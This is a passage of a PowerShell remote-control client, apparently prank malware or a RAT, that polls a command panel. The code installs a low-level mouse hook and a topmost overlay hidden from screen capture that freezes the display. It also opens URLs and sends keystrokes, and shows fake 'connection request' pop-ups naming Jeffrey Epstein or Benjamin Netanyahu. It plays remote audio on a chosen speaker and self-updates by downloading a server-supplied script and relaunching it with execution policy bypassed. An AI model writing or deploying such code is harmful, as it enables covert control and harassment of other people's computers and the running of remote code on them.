        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Job zatrzymany" -ForegroundColor Green
    }
}

# ============================================================
#  Nakladka Hz - ScriptBlock dla Start-Job (wartosc 17)
$overlayScriptBlock = {
    param([int]$Hz, [string]$StopEventName)

    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing

    Add-Type -ReferencedAssemblies 'System.Windows.Forms' -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Windows.Forms;

public struct POINT2 {
    public int X;
    public int Y;
}

public static class NativeMethods2 {

    [DllImport("user32.dll")]
    public static extern bool SetWindowDisplayAffinity(IntPtr hWnd, uint dwAffinity);

    [DllImport("user32.dll")]
    public static extern bool SetProcessDPIAware();

    [DllImport("user32.dll")]
    public static extern int GetWindowLong(IntPtr hWnd, int nIndex);

    [DllImport("user32.dll")]
    public static extern int SetWindowLong(IntPtr hWnd, int nIndex, int dwNewLong);

    [DllImport("user32.dll")]
    public static extern bool RegisterHotKey(IntPtr hWnd, int id, uint fsModifiers, uint vk);

    [DllImport("user32.dll")]
    public static extern bool UnregisterHotKey(IntPtr hWnd, int id);

    [DllImport("user32.dll")]
    public static extern bool GetCursorPos(out POINT2 lpPoint);

    [DllImport("user32.dll")]
    public static extern bool SetCursorPos(int X, int Y);

    public delegate IntPtr LowLevelMouseProc2(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll", SetLastError = true)]
    public static extern IntPtr SetWindowsHookEx(int idHook, LowLevelMouseProc2 lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    public static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    public static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [StructLayout(LayoutKind.Sequential)]
    public struct MSLLHOOKSTRUCT2 {
        public POINT2 pt;
        public uint mouseData;
        public uint flags;
        public uint time;
        public IntPtr dwExtraInfo;
    }

    public const int WH_MOUSE_LL2   = 14;
    public const int WM_MOUSEMOVE2  = 0x0200;

    public class OverlayForm2 : Form {
        public event EventHandler HotKeyPressed;
        protected override void WndProc(ref Message m) {
            const int WM_HOTKEY = 0x0312;
            if (m.Msg == WM_HOTKEY) {
                var h = HotKeyPressed;
                if (h != null) h(this, EventArgs.Empty);
            }
            base.WndProc(ref m);
        }
    }
}
"@

    $IntervalMs            = [int](1000 / $Hz)
    $WDA_EXCLUDEFROMCAPTURE = 0x00000011
    $GWL_EXSTYLE            = -20
    $WS_EX_TRANSPARENT      = 0x00000020
    $WS_EX_NOACTIVATE       = 0x08000000
    $WS_EX_LAYERED          = 0x00080000
    $MOD_CONTROL            = 0x0002
    $MOD_ALT                = 0x0001
    $VK_Q                   = 0x51
    $HOTKEY_ID              = 2

    $stopEvent = [System.Threading.EventWaitHandle]::OpenExisting($StopEventName)
    [void][NativeMethods2]::SetProcessDPIAware()

    $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $W = $screen.Width
    $H = $screen.Height

    $form                 = New-Object NativeMethods2+OverlayForm2
    $form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::None
    $form.Bounds          = $screen
    $form.TopMost         = $true
    $form.ShowInTaskbar   = $false
    $form.BackColor       = [System.Drawing.Color]::Black
    $form.KeyPreview      = $true

    $pb          = New-Object System.Windows.Forms.PictureBox
    $pb.Dock     = [System.Windows.Forms.DockStyle]::Fill
    $pb.SizeMode = [System.Windows.Forms.PictureBoxSizeMode]::StretchImage
    $form.Controls.Add($pb)

    $form.Add_Load({
        [NativeMethods2]::SetWindowDisplayAffinity($form.Handle, $WDA_EXCLUDEFROMCAPTURE) | Out-Null
        $ex = [NativeMethods2]::GetWindowLong($form.Handle, $GWL_EXSTYLE)
        $ex = $ex -bor $WS_EX_TRANSPARENT -bor $WS_EX_NOACTIVATE -bor $WS_EX_LAYERED
        [NativeMethods2]::SetWindowLong($form.Handle, $GWL_EXSTYLE, $ex) | Out-Null
        [NativeMethods2]::RegisterHotKey($form.Handle, $HOTKEY_ID, ($MOD_CONTROL -bor $MOD_ALT), $VK_Q) | Out-Null
    })

    $script:bmp = New-Object System.Drawing.Bitmap($W, $H)
    $script:gfx = [System.Drawing.Graphics]::FromImage($script:bmp)

    $script:mouseHook2  = [IntPtr]::Zero
    $script:cursorX2    = 0
    $script:cursorY2    = 0
    $script:desiredX2   = 0
    $script:desiredY2   = 0
    $script:ignoreNext2 = $false

    $p = New-Object POINT2
    if ([NativeMethods2]::GetCursorPos([ref]$p)) {
        $script:cursorX2  = $p.X
        $script:cursorY2  = $p.Y
        $script:desiredX2 = $p.X
        $script:desiredY2 = $p.Y
    }

    $script:mouseProc2 = [NativeMethods2+LowLevelMouseProc2]{
        param([int]$nCode, [IntPtr]$wParam, [IntPtr]$lParam)
        if ($nCode -ge 0) {
            $msg = $wParam.ToInt32()
            if ($msg -eq [NativeMethods2]::WM_MOUSEMOVE2) {
                $data = [Runtime.InteropServices.Marshal]::PtrToStructure($lParam, [type][NativeMethods2+MSLLHOOKSTRUCT2])
                if ($script:ignoreNext2) {
                    $script:ignoreNext2 = $false
                    return [NativeMethods2]::CallNextHookEx($script:mouseHook2, $nCode, $wParam, $lParam)
                }
                $dx = $data.pt.X - $script:cursorX2
                $dy = $data.pt.Y - $script:cursorY2
                $script:desiredX2 += $dx
                $script:desiredY2 += $dy
                if ($script:desiredX2 -lt 0)  { $script:desiredX2 = 0 }
                if ($script:desiredX2 -ge $W) { $script:desiredX2 = $W - 1 }
                if ($script:desiredY2 -lt 0)  { $script:desiredY2 = 0 }
                if ($script:desiredY2 -ge $H) { $script:desiredY2 = $H - 1 }
                return [IntPtr]1
            } else {
                $script:ignoreNext2 = $true
                [NativeMethods2]::SetCursorPos($script:desiredX2, $script:desiredY2) | Out-Null
                $script:cursorX2 = $script:desiredX2
                $script:cursorY2 = $script:desiredY2
                [System.Runtime.InteropServices.Marshal]::WriteInt32($lParam, 0, $script:desiredX2)
                [System.Runtime.InteropServices.Marshal]::WriteInt32($lParam, 4, $script:desiredY2)
            }
        }
        return [NativeMethods2]::CallNextHookEx($script:mouseHook2, $nCode, $wParam, $lParam)
    }

    $script:mouseHook2 = [NativeMethods2]::SetWindowsHookEx(14, $script:mouseProc2, [IntPtr]::Zero, 0)
    if ($script:mouseHook2 -eq [IntPtr]::Zero) { throw "Nie udalo sie zainstalowac mouse hooka." }

    $captureFrame = {
        $script:gfx.CopyFromScreen(0, 0, 0, 0, $script:bmp.Size)
        $old = $pb.Image
        $pb.Image = [System.Drawing.Bitmap]$script:bmp.Clone()
        if ($null -ne $old) { $old.Dispose() }
    }

    $timer          = New-Object System.Windows.Forms.Timer
    $timer.Interval = $IntervalMs
    $timer.Add_Tick({
        if ($stopEvent -and $stopEvent.WaitOne(0)) {
            & $cleanupAndExit
            return
        }
        $x = $script:desiredX2
        $y = $script:desiredY2
        if ($x -ne $script:cursorX2 -or $y -ne $script:cursorY2) {
            $script:ignoreNext2 = $true
            [NativeMethods2]::SetCursorPos($x, $y) | Out-Null
            $script:cursorX2 = $x
            $script:cursorY2 = $y
        }
        & $captureFrame
    })
    $timer.Start()

    $cleanupAndExit = {
        try { $timer.Stop() } catch { }
        if ($script:mouseHook2 -ne [IntPtr]::Zero) {
            try { [NativeMethods2]::UnhookWindowsHookEx($script:mouseHook2) | Out-Null } catch { }
            $script:mouseHook2 = [IntPtr]::Zero
        }
        try { [NativeMethods2]::UnregisterHotKey($form.Handle, $HOTKEY_ID) | Out-Null } catch { }
        if ($script:gfx) {
            try { $script:gfx.Dispose() } catch { }
            $script:gfx = $null
        }
        if ($script:bmp) {
            try { $script:bmp.Dispose() } catch { }
            $script:bmp = $null
        }
        if ($null -ne $pb.Image) {
            $image = $pb.Image
            $pb.Image = $null
            try { $image.Dispose() } catch { }
        }
        if ($stopEvent) {
            try { $stopEvent.Dispose() } catch { }
            $stopEvent = $null
        }
        if ($form -and -not $form.IsDisposed) {
            try { $form.Close() } catch { }
        }
    }
    $form.Add_KeyDown({
        if ($_.KeyCode -eq [System.Windows.Forms.Keys]::Escape) { & $cleanupAndExit }
    })
    $form.Add_HotKeyPressed({ & $cleanupAndExit })

    try {
        $form.ShowDialog() | Out-Null
    } finally {
        if ($script:mouseHook2 -ne [IntPtr]::Zero) {
            [NativeMethods2]::UnhookWindowsHookEx($script:mouseHook2) | Out-Null
        }
        [NativeMethods2]::UnregisterHotKey($form.Handle, $HOTKEY_ID) | Out-Null
    }
}

# ============================================================
#  Pomocnik MAG - laduje typ tylko raz
# ============================================================
function Ensure-MAG {
    if (-not ('MAG' -as [type])) {
        Add-Type 'using System;using System.Runtime.InteropServices;[StructLayout(LayoutKind.Sequential)]public struct MCE{[MarshalAs(UnmanagedType.ByValArray,SizeConst=25)]public float[] t;}public class MAG{[DllImport("Magnification.dll")]public static extern bool MagInitialize();[DllImport("Magnification.dll")]public static extern bool MagSetFullscreenColorEffect(ref MCE e);}'
    }
    [MAG]::MagInitialize() | Out-Null
}

# ============================================================
#  PETLA GLOWNA
# ============================================================
Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Skrypt uruchomiony. Monitoruje: $url" -ForegroundColor Green

function Write-Log {
    param([string]$Message, [ConsoleColor]$Color = [ConsoleColor]::Gray)
    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] $Message" -ForegroundColor $Color
}

function Invoke-PanelUrlOpen {
    param([string]$RequestId, [string]$EncodedUrl, [string]$Mode)

    if ($RequestId -notmatch '^[a-f0-9]{24}$') { throw 'Nieprawidlowy identyfikator polecenia URL.' }
    if ($Mode -notin @('1', '2', '3')) { throw 'Nieznany tryb otwierania URL.' }
    try {
        $targetUrl = [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($EncodedUrl))
    } catch {
        throw 'Nie udalo sie odczytac adresu URL z odpowiedzi serwera.'
    }

    $targetUri = $null
    if (-not [Uri]::TryCreate($targetUrl, [UriKind]::Absolute, [ref]$targetUri) -or
        $targetUri.Scheme -notin @('http', 'https') -or
        -not [string]::IsNullOrWhiteSpace($targetUri.UserInfo)) {
        throw 'Adres musi byc poprawnym URL HTTP lub HTTPS bez danych logowania.'
    }
    if ($Mode -eq '3' -and $targetUri.Host -notmatch '(^|\.)youtube\.com$' -and $targetUri.Host -ne 'youtu.be') {
        throw 'Tryb 3 wymaga adresu z youtube.com lub youtu.be.'
    }

    $browserProcess = Start-Process -FilePath $targetUri.AbsoluteUri -PassThru -ErrorAction Stop
    if ($Mode -eq '1') { return 'Otworzono URL w domyslnej przegladarce.' }

    Start-Sleep -Seconds 5
    $shell = New-Object -ComObject WScript.Shell
    $activated = $false
    if ($browserProcess -and $browserProcess.Id -gt 0) {
        try { $activated = $shell.AppActivate([int]$browserProcess.Id) } catch { }
    }
    if (-not $activated) {
        foreach ($processName in @('msedge', 'chrome', 'firefox', 'brave', 'opera')) {
            $browserWindows = @(Get-Process -Name $processName -ErrorAction SilentlyContinue |
                Where-Object { $_.MainWindowHandle -ne [IntPtr]::Zero } |
                Sort-Object StartTime -Descending)
            foreach ($browserWindow in $browserWindows) {
                try {
                    if ($shell.AppActivate([int]$browserWindow.Id)) { $activated = $true; break }
                } catch { }
            }
            if ($activated) { break }
        }
    }
    if (-not $activated) { throw 'URL zostal otwarty, ale nie udalo sie aktywowac okna przegladarki dla skrotu.' }

    if ($Mode -eq '2') {
        $shell.SendKeys('{F11}')
        return 'Otworzono URL i wyslano F11 po 5 sekundach.'
    }
    $shell.SendKeys('f')
    return 'Otworzono YouTube i wyslano F po 5 sekundach.'
}

function Show-ConfiguredTopmostMessage {
    param([string]$Command, [object]$Settings)

    $defaultMessages = @{
        '12_1' = 'Jeffrey Epstein chce sie polaczyc z urzadzeniem.'
        '12_2' = 'Otrzymano prosbe o polaczenie z urzadzeniem.'
        '13_1' = 'Benjamin Netanyahu chce sie polaczyc z urzadzeniem.'
        '13_2' = 'Urzadzenie otrzymalo nowa prosbe o polaczenie.'
    }
    $variant = '1'
    if ($Settings) {
        $activeKey = 'msg' + $Command + '_active_variant'
        $activeProperty = $Settings.PSObject.Properties[$activeKey]
        if ($activeProperty -and ([string]$activeProperty.Value) -in @('1', '2')) {
            $variant = [string]$activeProperty.Value
        }
    }
    $message = ''
    if ($Settings) {
        $variantKey = 'msg' + $Command + '_variant' + $variant
        $messageProperty = $Settings.PSObject.Properties[$variantKey]
        if ($messageProperty) { $message = [string]$messageProperty.Value }
    }
    if ([string]::IsNullOrWhiteSpace($message)) { $message = $defaultMessages[$Command + '_' + $variant] }

    if (-not ('AlwaysOnTopMessageBox' -as [type])) {
        Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class AlwaysOnTopMessageBox {
    [DllImport("user32.dll", EntryPoint = "MessageBoxW", CharSet = CharSet.Unicode)]
    public static extern int Show(IntPtr window, string text, string caption, uint type);
}
"@
    }

    $flags = [uint32]0x00050024
    [void][AlwaysOnTopMessageBox]::Show([IntPtr]::Zero, $message, 'Polaczenie urzadzenia', $flags)
}

function Get-MessageSettingValue {
    param([object]$Settings, [string]$Name, [object]$DefaultValue)

    if ($Settings) {
        $property = $Settings.PSObject.Properties[$Name]
        if ($property -and $null -ne $property.Value) { return $property.Value }
    }
    return $DefaultValue
}

function Show-ConfiguredLargeTopmostMessage {
    param([object]$Settings)

    $variant = [string](Get-MessageSettingValue -Settings $Settings -Name 'msg13_active_variant' -DefaultValue '1')
    if ($variant -notin @('1', '2')) { $variant = '1' }
    $message = [string](Get-MessageSettingValue -Settings $Settings -Name ('msg13_variant' + $variant) -DefaultValue 'Urzadzenie otrzymalo nowa prosbe o polaczenie.')
    $yesText = [string](Get-MessageSettingValue -Settings $Settings -Name 'msg13_button_yes' -DefaultValue 'Tak')
    $noText = [string](Get-MessageSettingValue -Settings $Settings -Name 'msg13_button_no' -DefaultValue 'Nie')
    $widthPercent = [int](Get-MessageSettingValue -Settings $Settings -Name 'msg13_width_percent' -DefaultValue 40)
    $heightPercent = [int](Get-MessageSettingValue -Settings $Settings -Name 'msg13_height_percent' -DefaultValue 30)
    $fontSize = [int](Get-MessageSettingValue -Settings $Settings -Name 'msg13_font_size' -DefaultValue 30)
    $position = [string](Get-MessageSettingValue -Settings $Settings -Name 'msg13_position' -DefaultValue 'center')
    if ($widthPercent -lt 25 -or $widthPercent -gt 100) { $widthPercent = 40 }
    if ($heightPercent -lt 20 -or $heightPercent -gt 100) { $heightPercent = 30 }
    if ($fontSize -lt 14 -or $fontSize -gt 72) { $fontSize = 30 }
    if ([string]::IsNullOrWhiteSpace($message)) { $message = 'Urzadzenie otrzymalo nowa prosbe o polaczenie.' }
    if ([string]::IsNullOrWhiteSpace($yesText)) { $yesText = 'Tak' }
    if ([string]::IsNullOrWhiteSpace($noText)) { $noText = 'Nie' }

    Add-Type -AssemblyName System.Windows.Forms -ErrorAction SilentlyContinue
    Add-Type -AssemblyName System.Drawing -ErrorAction SilentlyContinue

    $screenBounds = [System.Windows.Forms.Screen]::PrimaryScreen.WorkingArea
    $windowWidth = [Math]::Max(1, [Math]::Min($screenBounds.Width, [int][Math]::Round($screenBounds.Width * $widthPercent / 100.0)))
    $windowHeight = [Math]::Max(1, [Math]::Min($screenBounds.Height, [int][Math]::Round($screenBounds.Height * $heightPercent / 100.0)))
    $marginX = [int][Math]::Round($screenBounds.Width * 0.02)
    $marginY = [int][Math]::Round($screenBounds.Height * 0.02)
    switch ($position) {
        'top-left' { $left = $screenBounds.Left + $marginX; $top = $screenBounds.Top + $marginY }
        'top-center' { $left = $screenBounds.Left + [int](($screenBounds.Width - $windowWidth) / 2); $top = $screenBounds.Top + $marginY }
        'top-right' { $left = $screenBounds.Right - $windowWidth - $marginX; $top = $screenBounds.Top + $marginY }
        'middle-left' { $left = $screenBounds.Left + $marginX; $top = $screenBounds.Top + [int](($screenBounds.Height - $windowHeight) / 2) }
        'middle-right' { $left = $screenBounds.Right - $windowWidth - $marginX; $top = $screenBounds.Top + [int](($screenBounds.Height - $windowHeight) / 2) }
        'bottom-left' { $left = $screenBounds.Left + $marginX; $top = $screenBounds.Bottom - $windowHeight - $marginY }
        'bottom-center' { $left = $screenBounds.Left + [int](($screenBounds.Width - $windowWidth) / 2); $top = $screenBounds.Bottom - $windowHeight - $marginY }
        'bottom-right' { $left = $screenBounds.Right - $windowWidth - $marginX; $top = $screenBounds.Bottom - $windowHeight - $marginY }
        default { $left = $screenBounds.Left + [int](($screenBounds.Width - $windowWidth) / 2); $top = $screenBounds.Top + [int](($screenBounds.Height - $windowHeight) / 2) }
    }
    $left = [Math]::Max($screenBounds.Left, [Math]::Min($left, $screenBounds.Right - $windowWidth))
    $top = [Math]::Max($screenBounds.Top, [Math]::Min($top, $screenBounds.Bottom - $windowHeight))

    $form = New-Object System.Windows.Forms.Form
    $form.Text = 'Komunikat'
    $form.TopMost = $true
    $form.ShowInTaskbar = $false
    $form.StartPosition = 'Manual'
    $form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::FixedDialog
    $form.AutoScaleMode = [System.Windows.Forms.AutoScaleMode]::None
    $form.MaximizeBox = $false
    $form.MinimizeBox = $false
    $form.Size = [System.Drawing.Size]::new($windowWidth, $windowHeight)
    $form.Location = [System.Drawing.Point]::new($left, $top)
    $form.Font = [System.Drawing.Font]::new('Segoe UI', [single]$fontSize, [System.Drawing.FontStyle]::Regular)

    $layout = New-Object System.Windows.Forms.TableLayoutPanel
    $layout.Dock = [System.Windows.Forms.DockStyle]::Fill
    $layout.ColumnCount = 1
    $layout.RowCount = 2
    $layout.Padding = [System.Windows.Forms.Padding]::new(14)
    $bodyRow = New-Object System.Windows.Forms.RowStyle
    $bodyRow.SizeType = [System.Windows.Forms.SizeType]::Percent
    $bodyRow.Height = 72
    $buttonRow = New-Object System.Windows.Forms.RowStyle
    $buttonRow.SizeType = [System.Windows.Forms.SizeType]::Percent
    $buttonRow.Height = 28
    [void]$layout.RowStyles.Add($bodyRow)
    [void]$layout.RowStyles.Add($buttonRow)

    $body = New-Object System.Windows.Forms.Label
    $body.Dock = [System.Windows.Forms.DockStyle]::Fill
    $body.Text = $message
    $body.TextAlign = [System.Drawing.ContentAlignment]::MiddleCenter
    $body.Font = [System.Drawing.Font]::new('Segoe UI', [single]$fontSize, [System.Drawing.FontStyle]::Regular)
    $body.Padding = [System.Windows.Forms.Padding]::new(12)
    $body.UseCompatibleTextRendering = $true

    $buttonPanel = New-Object System.Windows.Forms.FlowLayoutPanel
    $buttonPanel.Dock = [System.Windows.Forms.DockStyle]::Fill
    $buttonPanel.FlowDirection = [System.Windows.Forms.FlowDirection]::LeftToRight
    $buttonPanel.WrapContents = $false
    $buttonWidth = [int][Math]::Max(55, [Math]::Min(320, ($windowWidth - 70) / 2.4))
    $buttonPanel.Padding = [System.Windows.Forms.Padding]::new([int][Math]::Max(0, (($windowWidth - 28) - (2 * $buttonWidth + 18)) / 2), 8, 0, 0)
    $buttonHeight = [int][Math]::Max(32, [Math]::Min(88, ($windowHeight - 60) * 0.2))
    $buttonFontSize = [single][Math]::Max(12, [Math]::Min(30, $fontSize * 0.62))

    $yesButton = New-Object System.Windows.Forms.Button
    $yesButton.Text = $yesText
    $yesButton.DialogResult = [System.Windows.Forms.DialogResult]::Yes
    $yesButton.Size = [System.Drawing.Size]::new($buttonWidth, $buttonHeight)
    $yesButton.Font = [System.Drawing.Font]::new('Segoe UI', $buttonFontSize, [System.Drawing.FontStyle]::Bold)
    $yesButton.Margin = [System.Windows.Forms.Padding]::new(0, 0, 18, 0)
    $noButton = New-Object System.Windows.Forms.Button
    $noButton.Text = $noText
    $noButton.DialogResult = [System.Windows.Forms.DialogResult]::No
    $noButton.Size = [System.Drawing.Size]::new($buttonWidth, $buttonHeight)
    $noButton.Font = [System.Drawing.Font]::new('Segoe UI', $buttonFontSize, [System.Drawing.FontStyle]::Bold)
    $noButton.Margin = [System.Windows.Forms.Padding]::new(0)
    [void]$buttonPanel.Controls.Add($yesButton)
    [void]$buttonPanel.Controls.Add($noButton)
    [void]$layout.Controls.Add($body, 0, 0)
    [void]$layout.Controls.Add($buttonPanel, 0, 1)
    [void]$form.Controls.Add($layout)
    $form.AcceptButton = $yesButton
    $form.CancelButton = $noButton
    try { [void]$form.ShowDialog() }
    finally { $form.Dispose() }
}

function Send-UpdateFailure {
    param([string]$RequestId, [string]$Message)
    if ([string]::IsNullOrWhiteSpace($RequestId)) { return }

    $ackHeaders = @{
        'X-Update-Key' = $key
        'X-Device-Id' = $computerId
        'X-Device-Installed-At' = $installedAt
        'X-Update-Only' = 'true'
        'X-Update-Request-Id' = $RequestId
        'X-Update-Status' = 'failed'
        'X-Update-Message' = $Message
    }
    try {
        Invoke-WebRequest -Method Get -Uri $url -Headers $ackHeaders -UseBasicParsing -TimeoutSec 15 | Out-Null
    } catch {
        Write-Log "Nie udalo sie wyslac potwierdzenia bledu: $($_.Exception.Message)" Yellow
    }
}

function Restart-WithUpdatedScript {
    param([string]$RequestId, [string]$Version, [string]$Status = 'installed')

    if ($Version) { $env:PRO_POLL_CLIENT_VERSION = $Version }

    $arguments = '-NoProfile -ExecutionPolicy Bypass -File "{0}" -pendingUpdateRequestId {1} -pendingUpdateStatus {2} -installedAt "{3}"' -f $scriptPath, $RequestId, $Status, $installedAt
    Start-Process -FilePath 'powershell.exe' -ArgumentList $arguments -NoNewWindow | Out-Null
    Write-Log 'Uruchomiono nowa wersje skryptu.' Green
    exit 0
}

function Invoke-SelfUpdate {
    param(
        [string]$RequestId,
        [string]$Version,
        [string]$UpdateUrl
    )

    $parsedUrl = $null
    $numericRequestId = 0
    if (-not [int]::TryParse($RequestId, [ref]$numericRequestId) -or
        -not [Uri]::TryCreate($UpdateUrl, [UriKind]::Absolute, [ref]$parsedUrl) -or
        $parsedUrl.Scheme -ne 'https') {
        Send-UpdateFailure -RequestId $RequestId -Message 'Nieprawidlowy identyfikator lub adres aktualizacji.'
        Write-Log 'Serwer zwrocil nieprawidlowe dane aktualizacji.' Red
        return $false
    }

    $updateGuid = [Guid]::NewGuid().ToString('N')
    $tempPath = Join-Path $scriptDirectory ('.pro-update-{0}.ps1' -f $updateGuid)
    try {
        Write-Log "Pobieram aktualizacje $Version..." Cyan
        Invoke-WebRequest -Method Get -Uri $parsedUrl.AbsoluteUri -OutFile $tempPath -UseBasicParsing -TimeoutSec 120
        if (-not (Test-Path -LiteralPath $tempPath -PathType Leaf) -or
            (Get-Item -LiteralPath $tempPath).Length -eq 0) {
            throw 'Pobrany plik jest pusty.'
        }

        $tokens = $null
        $parseErrors = $null
        [System.Management.Automation.Language.Parser]::ParseFile($tempPath, [ref]$tokens, [ref]$parseErrors) | Out-Null
        if ($parseErrors.Count -gt 0) {
            throw ('Pobrany skrypt ma bledy skladni: ' + $parseErrors[0].Message)
        }

        Move-Item -LiteralPath $tempPath -Destination $scriptPath -Force
        Restart-WithUpdatedScript -RequestId $RequestId -Version $Version -Status 'installed'
        return $true
    } catch {
        $message = $_.Exception.Message
        Write-Log "Aktualizacja nie powiodla sie: $message" Red
        Send-UpdateFailure -RequestId $RequestId -Message $message
        return $false
    } finally {
        Remove-Item -LiteralPath $tempPath -Force -ErrorAction SilentlyContinue
    }
}


function Receive-AudioPlaybackJob {
    if (-not $script:audioJob -or $script:audioJob.State -notin @('Completed', 'Failed', 'Stopped')) { return }
    try {
        $jobOutput = @(Receive-Job -Job $script:audioJob -ErrorAction SilentlyContinue 2>&1)
        foreach ($line in $jobOutput) {
            if ($line -is [System.Management.Automation.ErrorRecord]) {
                Write-Log "Audio job failed: $($line.Exception.Message)" Yellow
                continue
            }
            $message = [string]$line
            if ($message.StartsWith('AUDIO_FAILED:')) { Write-Log $message.Substring(13) Yellow }
            elseif ($message -eq 'AUDIO_OK') { Write-Log 'Zakonczono odtwarzanie audio.' Green }
            elseif ($message) { Write-Log $message DarkGray }
        }
        if ($script:audioJob.State -eq 'Failed') { Write-Log 'Zadanie odtwarzania audio zakonczylo sie bledem.' Yellow }
    } catch {
        Write-Log "Blad zadania audio: $($_.Exception.Message)" Yellow
    } finally {
        Remove-Job -Job $script:audioJob -Force -ErrorAction SilentlyContinue
        $script:audioJob = $null
    }
}

function Start-PanelAudioPlayback {
    param([object]$Settings)
    try {
        if (-not $Settings -or [string]::IsNullOrWhiteSpace([string]$Settings.url)) {
            Write-Log 'Komenda 19 pominieta: w panelu nie ustawiono adresu MP3/WAV.' Yellow
            return
        }
        if ([string]::IsNullOrWhiteSpace([string]$Settings.device_id)) {
            Write-Log 'Komenda 19 pominieta: w panelu nie wybrano glosnika.' Yellow
            return
        }
        $volume = 0
        if (-not [int]::TryParse([string]$Settings.volume, [ref]$volume) -or $volume -lt 0 -or $volume -gt 100) {
            Write-Log 'Komenda 19 pominieta: ustawiona glosnosc jest nieprawidlowa.' Yellow
            return
        }
        Receive-AudioPlaybackJob
        if ($script:audioJob) {
            Write-Log 'Pomijam komende 19: poprzednie odtwarzanie audio jeszcze trwa.' Yellow
            return
        }
        $audioUrl = [string]$Settings.url
        $audioDeviceId = [string]$Settings.device_id
        $script:audioJob = Start-Job -ArgumentList @($coreAudioSource, $mediaPlayerSource, $audioUrl, $audioDeviceId, $volume) -ScriptBlock {
            param($endpointSource, $playerSource, $audioUrl, $deviceId, $volumePercent)
            $ErrorActionPreference = 'Stop'
            $temporaryAudioPath = $null
            try {
                if ($PSVersionTable.PSEdition -eq 'Desktop') {
                    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
                }
                if (-not ('AudioSpeakerScript.AudioEndpointControl' -as [type])) {
                    Add-Type -TypeDefinition $endpointSource -Language CSharp
                }
                if (-not ('AudioSpeakerScript.WindowsMediaPlayback' -as [type])) {
                    Add-Type -AssemblyName PresentationCore, WindowsBase
                    $mediaReferences = @(
                        [System.Windows.Media.MediaPlayer].Assembly.Location,
                        [System.Windows.Threading.Dispatcher].Assembly.Location
                    )
                    Add-Type -TypeDefinition $playerSource -Language CSharp -ReferencedAssemblies $mediaReferences
                }
                $selectedDevice = [AudioSpeakerScript.AudioEndpointControl]::GetActiveRenderDevices() |
                    Where-Object { $_.Id -eq $deviceId } | Select-Object -First 1
                if (-not $selectedDevice) { throw 'The selected audio output is unavailable.' }
                $parsedAudioUrl = $null
                if (-not [Uri]::TryCreate($audioUrl, [UriKind]::Absolute, [ref]$parsedAudioUrl) -or
                    $parsedAudioUrl.Scheme -notin @('http', 'https')) {
                    throw 'The audio URL is invalid.'
                }
                $extension = [IO.Path]::GetExtension($parsedAudioUrl.AbsolutePath).ToLowerInvariant()
                if ($extension -notin @('.mp3', '.wav')) { throw 'The URL must point directly to an MP3 or WAV file.' }
                if ($volumePercent -lt 0 -or $volumePercent -gt 100) { throw 'The volume must be between 0 and 100.' }
                $temporaryAudioPath = Join-Path $env:TEMP ('audio-' + [Guid]::NewGuid().ToString('N') + $extension)
                Invoke-WebRequest -Uri $parsedAudioUrl.AbsoluteUri -OutFile $temporaryAudioPath -UseBasicParsing -TimeoutSec 90
                if (-not (Test-Path -LiteralPath $temporaryAudioPath -PathType Leaf) -or
                    (Get-Item -LiteralPath $temporaryAudioPath).Length -eq 0) {
                    throw 'The downloaded audio file is empty.'
                }
                [AudioSpeakerScript.AudioEndpointControl]::SetDefaultRenderDevice($selectedDevice.Id)
                [AudioSpeakerScript.AudioEndpointControl]::SetVolume($selectedDevice.Id, $volumePercent)
                [AudioSpeakerScript.WindowsMediaPlayback]::Play($temporaryAudioPath)
                'AUDIO_OK'
            } catch {
                'AUDIO_FAILED:' + $_.Exception.Message
            } finally {
                if ($temporaryAudioPath -and (Test-Path -LiteralPath $temporaryAudioPath -PathType Leaf)) {
                    Remove-Item -LiteralPath $temporaryAudioPath -Force -ErrorAction SilentlyContinue
                }
            }
        }
        Write-Log 'Uruchomiono odtwarzanie audio z ustawieniami panelu.' Cyan
    } catch {
        Write-Log "Blad komendy audio 19: $($_.Exception.Message)" Yellow
    }
}

Write-Log "Skrypt uruchomiony. Monitoruje komputer $computerId pod adresem $url" Green

try {
while ($true) {
    try {
        Receive-AudioPlaybackJob
        $headers = @{
            'X-Update-Key' = $key
            'X-Device-Id' = $computerId
            'X-Device-Installed-At' = $installedAt
            'X-Program' = $programName
            'X-Program-Version' = $programVersion
            'Accept' = 'text/plain'
        }

        if ($pendingUpdateRequestId -and $pendingUpdateStatus) {
            $headers['X-Update-Request-Id'] = $pendingUpdateRequestId
            $headers['X-Update-Status'] = $pendingUpdateStatus
            $headers['X-Update-Message'] = 'Nowa wersja skryptu uruchomiona.'
        }

        $openUrlAckSentId = ''
        if ($pendingOpenUrlAckId -and $pendingOpenUrlAckStatus) {
            $headers['X-Open-URL-Ack-Id'] = $pendingOpenUrlAckId
            $headers['X-Open-URL-Ack-Status'] = $pendingOpenUrlAckStatus
            $headers['X-Open-URL-Ack-Message'] = [Convert]::ToBase64String(
                [System.Text.Encoding]::UTF8.GetBytes($pendingOpenUrlAckMessage)
            )
            $openUrlAckSentId = $pendingOpenUrlAckId
        }

        if ($audioSyncPending) {
            try {
                $audioDevicesJson = Get-PanelAudioDevicesJson
                if (-not $audioDevicesJson) { throw 'Audio device scan returned no data.' }
                $parsedAudioDevices = ConvertFrom-Json -InputObject $audioDevicesJson -ErrorAction Stop
                $audioDevicesJson = ConvertTo-Json -InputObject @($parsedAudioDevices) -Depth 4 -Compress
                $audioBytes = [System.Text.Encoding]::UTF8.GetBytes($audioDevicesJson)
                if ($audioBytes.Length -gt 4000) { throw 'Lista glosnikow przekracza bezpieczny limit synchronizacji 4 KB.' }
                $headers['X-Audio-Devices'] = [Convert]::ToBase64String($audioBytes)
